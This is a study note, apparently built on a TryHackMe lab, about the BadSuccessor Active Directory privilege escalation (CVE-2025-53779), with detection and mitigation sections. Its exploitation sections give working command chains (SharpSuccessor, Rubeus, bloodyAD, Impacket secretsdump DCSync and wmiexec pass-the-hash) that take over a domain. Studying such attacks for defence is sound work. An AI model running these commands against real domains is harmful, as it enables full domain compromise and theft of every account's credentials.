---
title: "BadSuccessor Attack"
created: 2026-11-12
updated: 2026-12-25
type: technique
tags: [technique, active-directory, privilege-escalation, windows, kerberos, dmsa]
---

# BadSuccessor Attack

A privilege escalation attack discovered by **Akamai researchers in 2025**. It abuses the dMSA succession mechanism to impersonate any account in the domain — including Domain Admin.

This was a **design flaw** rather than a coding error. As first released, the succession feature didn't check whether the person who set it up had any right to the target account.

> **Status: patched.** Microsoft fixed this as **CVE-2025-53779** on August 12, 2025 (KB5063878 for Windows Server 2025, build 26100.4946). The KDC now checks that the link is mutual before it issues a usable ticket, so pointing a dMSA at Administrator on its own no longer works. The chain below is for **unpatched** Server 2025 DCs.
>
> It still matters on a patched domain. If you already control the target object, you can link it to a dMSA from both sides and pull its keys, as an alternative to shadow credentials or targeted Kerberoasting. In a domain you already own, it is another way to dump specific accounts without a DCSync.

---

## Prerequisites

Three requirements for the original chain:

1. **At least one unpatched Windows Server 2025 domain controller** in the domain. The domain doesn't have to be using dMSAs.
2. **CreateChild permission on any Organizational Unit (OU)**, either for all child objects or for dMSAs. A container such as `CN=Managed Service Accounts` works as well.
3. **A KDS root key in the forest**. Without one no dMSA can be created. A forest that uses gMSAs already has it, and `Get-KdsRootKey` shows it.

CreateChild is a common delegation: helpdesk staff often have it so that they can create user accounts or computer objects. A delegation limited to those two types isn't enough, one for all child objects is. Akamai found non-admin users with the needed rights in 91% of the environments they examined. Other permissions that also work: GenericAll, WriteDACL, or WriteOwner on an OU.

See [[Organizational Units and DACLs]] for why these permissions are common and how to enumerate them.

---

## How It Works

1. **Create a dMSA object** in an OU where you have CreateChild
2. **Set `msDS-ManagedAccountPrecededByLink`** to point to the target account (e.g., `CN=Administrator,CN=Users,DC=domain,DC=local`)
3. **Set `msDS-DelegatedMSAState` to 2**, which marks the succession as already completed
4. **Request Kerberos tickets as the dMSA**: the DC sees the succession link, looks up the target account, and includes the target's Kerberos keys in the response
5. **Act as the target**: the dMSA's ticket already carries the target's privileges, and the keys let you authenticate as the target directly

On an unpatched DC, the critical flaw is in step 4: it performs **no authorization check**. It doesn't verify that whoever created the dMSA had any right to access the target account's credentials.

![Unpatched: the dMSA points at Administrator, nothing changes on Administrator, and the KDC issues a ticket with its rights and keys.](../../../Attachments/figures/badsuccessor-unpatched.svg)

![Patched: Administrator has to point back at the dMSA, and without that link the KDC gives no usable ticket.](../../../Attachments/figures/badsuccessor-patched.svg)

See [[Managed Service Accounts]] for how dMSA succession is supposed to work legitimately.

---

## Reconnaissance

Before exploiting, find accounts with CreateChild (or GenericAll, WriteDACL, WriteOwner) on OUs.

### From Windows (PowerShell)

```powershell
# Using a dedicated script
Get-BadSuccessorOUPermissions.ps1

# Or manually reading DACLs on OUs
(Get-Acl "AD:\OU=TargetOU,DC=domain,DC=local").Access |
    Where-Object { $_.ActiveDirectoryRights -match 'CreateChild|GenericAll|WriteDacl|WriteOwner' }
```

### From Linux

**LDAP signing** is a common obstacle. Windows Server 2025 requires it by default in new AD deployments, so the DC rejects unsigned SASL binds and simple binds over plain LDAP. A plain `ldapsearch -x` on port 389 then fails with `strongerAuthRequired`. Use LDAPS (`-H ldaps://`, or `-use-ldaps` in `dacledit.py`), or tools like **nxc** and **bloodyAD** that handle signing for you.

```bash
# bloodyAD — find everything you can write/create
bloodyAD -d domain.local -u USER -p PASS --host DC-FQDN get writable --detail

# nxc — read DACLs on a specific OU
nxc ldap DC_IP -u USER -p PASS -d domain.local \
    -M daclread -o TARGET_DN="OU=SomeOU,DC=domain,DC=local" ACTION=read
```

Look for `msDS-DelegatedManagedServiceAccount: CREATE_CHILD` on an OU — that's the permission that enables this attack.

See [[Enumeration & Reconnaissance]] for general AD enumeration tools and [[Organizational Units and DACLs]] for DACL details.

---

## Exploitation from Windows (SharpSuccessor + Rubeus)

### Step 1: Create the malicious dMSA

**[SharpSuccessor](https://github.com/logangoins/SharpSuccessor)** creates the dMSA and configures the succession link in one command:

```
SharpSuccessor.exe add /impersonate:Administrator /path:"OU=SomeOU,DC=domain,DC=local" /account:USERNAME /name:dmsa_name
```

- `/impersonate` — the account to take over
- `/path` — the OU where you have CreateChild
- `/account` — the user allowed to retrieve the dMSA's credentials (you)
- `/name` — the new dMSA

This creates a dMSA object, sets `msDS-ManagedAccountPrecededByLink` to Administrator, and sets `msDS-DelegatedMSAState` to 2. The current version also writes the link attributes on the target, so it expects write access there (the post-patch case).

### Step 2: Extract a TGT with Rubeus tgtdeleg

```
Rubeus.exe tgtdeleg /nowrap
```

**The tgtdeleg trick:** Without elevation, Windows won't give you the session key of your own TGT, so a dumped TGT isn't usable. Rubeus works around this by **faking a Kerberos delegation request**. It asks the GSS-API for a delegated context to a service with unconstrained delegation (`HOST/DC`). Windows then builds an AP-REQ with a forwarded TGT (a KRB_CRED) inside its authenticator. Rubeus reads the service ticket's session key from the local cache, decrypts the authenticator, and takes the TGT out.

See [[Credential Extraction & Abuse]] for more Rubeus capabilities.

### Step 3: Request a TGS as the dMSA

```
Rubeus.exe asktgs /targetuser:dmsa_name$ /service:krbtgt/domain.local /dmsa /opsec /nowrap /ptt /ticket:<TGT>
```

- `/ticket:<TGT>` — present the extracted TGT from step 2
- `/service:krbtgt/domain.local` — request from the KDC
- `/targetuser:dmsa_name$` — act as the dMSA (note the `$` suffix — see [[Managed Service Accounts]])
- `/dmsa` — build the request as a dMSA request
- `/opsec` — shape the request like a genuine Windows TGS-REQ. It only works with AES256 by default
- `/ptt` — inject the resulting ticket into the current session

The DC processes this, sees the dMSA's succession link to Administrator, and includes **Administrator's Kerberos keys** in the `previous-keys` field of the response. Which keys you get depends on the target's `msDS-SupportedEncryptionTypes`: Akamai found that an account without that attribute returns only its RC4 key, which is the NT hash.

### Step 4: Get a service ticket with the dMSA's ticket

```
Rubeus.exe asktgs /user:dmsa_name$ /service:cifs/DC-HOSTNAME.domain.local /dmsa /opsec /nowrap /ptt /ticket:<DMSA_TICKET>
```

This requests a CIFS (file sharing) service ticket for the DC with the ticket from step 3. No stolen key is needed here: the dMSA's ticket already carries Administrator's privileges. You can now access the DC's admin shares — `\\DC\C$`, `\\DC\ADMIN$` — with those rights.

For the full Kerberos authentication flow (TGT → TGS → service access), see [[Kerberos Authentication Flow]].

---

## Exploitation from Linux (bloodyAD + Impacket)

### Step 1: Create the dMSA with bloodyAD

```bash
# Unpatched DC (before build 26100.4946): only the dMSA is written
bloodyAD -d domain.local -u USER -p PASS --host DC-FQDN add badSuccessor dmsa_name --prepatch

# Patched DC: also writes the link on the target, so you need write access to it
bloodyAD -d domain.local -u USER -p PASS --host DC-FQDN add badSuccessor dmsa_name -t 'CN=target,CN=Users,DC=domain,DC=local'
```

This creates the dMSA, sets the succession link (defaults to impersonating Administrator), requests the dMSA's ticket, and outputs:
- A `.ccache` file containing the dMSA's Kerberos TGT
- The target account's Kerberos keys, listed under "previous keys"

### ccache Files

On Windows, Kerberos tickets live in memory (managed by `lsass.exe`). On Linux, they're stored in **files** with a `.ccache` extension. The environment variable `KRB5CCNAME` tells all Kerberos-aware tools which file to use:

```bash
export KRB5CCNAME=dmsa_name_ts.ccache
```

This is the Linux equivalent of having a ticket cached in your Windows logon session. Any tool that accepts `-k -no-pass` flags will read credentials from this file instead of prompting for a password.

### Step 2: Get a CIFS service ticket

```bash
export KRB5CCNAME=dmsa_name_ts.ccache
getST.py -dc-ip DC_IP -spn 'cifs/DC-FQDN' 'domain.local/dmsa_name$' -k -no-pass
```

- `-spn 'cifs/DC-FQDN'` — the Service Principal Name identifying the file sharing service on the DC. SPNs use the format `service/hostname` — see [[Kerberos Authentication Flow]] for details
- `-k -no-pass` — authenticate via Kerberos using the ccache file, no password prompt
- The `$` in `dmsa_name$` is required — it's a machine/service account

This saves a new ccache file named after the user and the service, `dmsa_name$@cifs_DC-FQDN@DOMAIN.LOCAL.ccache`.

### Step 3: DCSync — dump all domain password hashes

```bash
export KRB5CCNAME='dmsa_name$@cifs_DC-FQDN@DOMAIN.LOCAL.ccache'
secretsdump.py -k -no-pass 'dmsa_name$'@DC-FQDN
```

This performs a **DCSync attack**, which abuses the Directory Replication Service of Active Directory (DRSUAPI) to request every account's password hash. Because the dMSA has Administrator's privileges, the DC treats this as a legitimate replication request and returns the hashes.

The output includes NTLM hashes for every domain account: Administrator, krbtgt, all service accounts, all users.

See [[Windows AD Privilege Escalation]] for a full explanation of DCSync and other domain escalation techniques.

### Step 4: Pass-the-Hash for a shell

```bash
wmiexec.py 'domain.local/administrator@DC_IP' -hashes :<NTLM_HASH>
```

This uses the extracted NTLM hash of Administrator to open a shell on the DC. The password doesn't have to be cracked. Windows NTLM authentication verifies the hash itself, not the password. See [[NTLM (NT LAN Manager)]] for how Pass-the-Hash works, and [[Remote Execution & Lateral Movement]] for wmiexec details.

**Impact after cleanup:** the DCSync is also possible from Windows, because the ticket obtained there carries the same rights. Deleting the dMSA afterwards doesn't invalidate the stolen hashes. Every password must be reset, including that of `krbtgt`, which has to be reset twice.

---

## Detection

Events 5137 and 5136 appear only if directory service changes are audited and the OUs carry a matching SACL, so configure both first.

- **Monitor dMSA creation (Event ID 5137)**: any new `msDS-DelegatedManagedServiceAccount` object, especially with `msDS-DelegatedMSAState` already set to 2 (skipping the normal progression)
- **Audit OU permissions**: identify all non-admin accounts with CreateChild on any OU; these are the attack surface. See [[Organizational Units and DACLs]]
- **Watch succession links (Event ID 5136)**: `msDS-ManagedAccountPrecededByLink` pointing to high-value accounts (Administrator, members of Domain Admins, service accounts with elevated privileges) is always suspicious
- **Mutual links (patched domains)**: the target now has to point back at the dMSA, so audit writes to `msDS-SupersededManagedAccountLink` and `msDS-SupersededServiceAccountState` as well. (Microsoft's dMSA overview spells the first one `msDS-SupersededManagedServiceAccountLink`, but the schema name is the one here.) A finished migration leaves a **disabled** account behind, so a link to an account that is still enabled is suspicious. So is a new dMSA linked to an account that was disabled long ago
- **Key package requests (Event ID 2946)**: logged in the DC's Directory Service log when a dMSA's TGT includes its key package. Review entries for dMSAs you don't recognize
- **DCSync detection**: monitor for DRSUAPI replication requests from non-DC machines. See [[Windows AD Privilege Escalation]]
- **Kerberos anomalies**: new machine accounts (names ending in `$`) that never existed before, suddenly requesting TGTs and TGS tickets for high-privilege targets

---

## Mitigation

1. **Patch every Windows Server 2025 DC**: the August 12, 2025 update (CVE-2025-53779) closes the direct escalation path
2. **Restrict dMSA creation**: ensure only trusted administrators have CreateChild on OUs, or specifically deny creation of `msDS-DelegatedManagedServiceAccount` objects via the OU DACL
3. **Audit OU delegations**: review who has CreateChild, GenericAll, WriteDACL, or WriteOwner on every OU in the domain
4. **Limit who can write the migration links**: reserve dMSAs and these attributes for Tier 0. After the patch the KDC ignores a one-way link, but nothing stops anyone with the right from writing one
5. **Find who can do it now**: run Akamai's `Get-BadSuccessorOUPermissions.ps1` and review every identity it lists
6. **Monitor for new dMSA objects**: alert on creation of any dMSA, require approval workflows
7. **Limit replication rights**: restrict which accounts can perform DCSync. This only helps when the impersonated account isn't a domain admin, because those can replicate anyway

---

## Related Notes

- [[Managed Service Accounts]]
- [[Organizational Units and DACLs]]
- [[Kerberos Authentication Flow]]
- [[Kerberos Authentication Attacks in Active Directory]]
- [[Credential Extraction & Abuse]]
- [[Windows AD Privilege Escalation]]
- [[NTLM (NT LAN Manager)]]
- [[Remote Execution & Lateral Movement]]
- [[Enumeration & Reconnaissance]]

## References

- [Akamai: Abusing dMSA for privilege escalation in Active Directory](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [Akamai: Analyzing the BadSuccessor patch (CVE-2025-53779)](https://www.akamai.com/blog/security-research/badsuccessor-is-dead-analyzing-badsuccessor-patch)
- [SpecterOps: Understanding and mitigating BadSuccessor](https://specterops.io/blog/2025/05/27/understanding-mitigating-badsuccessor/)
- [Microsoft: KB5063878, Windows Server 2025 build 26100.4946](https://support.microsoft.com/en-au/servicing/os/windows-server/2025/08/august-12-2025-kb5063878-os-build-26100-4946)
- [Microsoft MS-ADA2: Attribute msDS-SupersededManagedAccountLink](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada2/c5b9ddb6-a9dd-4bdc-9a68-775fb346f21e)
- Based on: TryHackMe, [*AD: BadSuccessor*](https://tryhackme.com/room/adbadsuccessor)

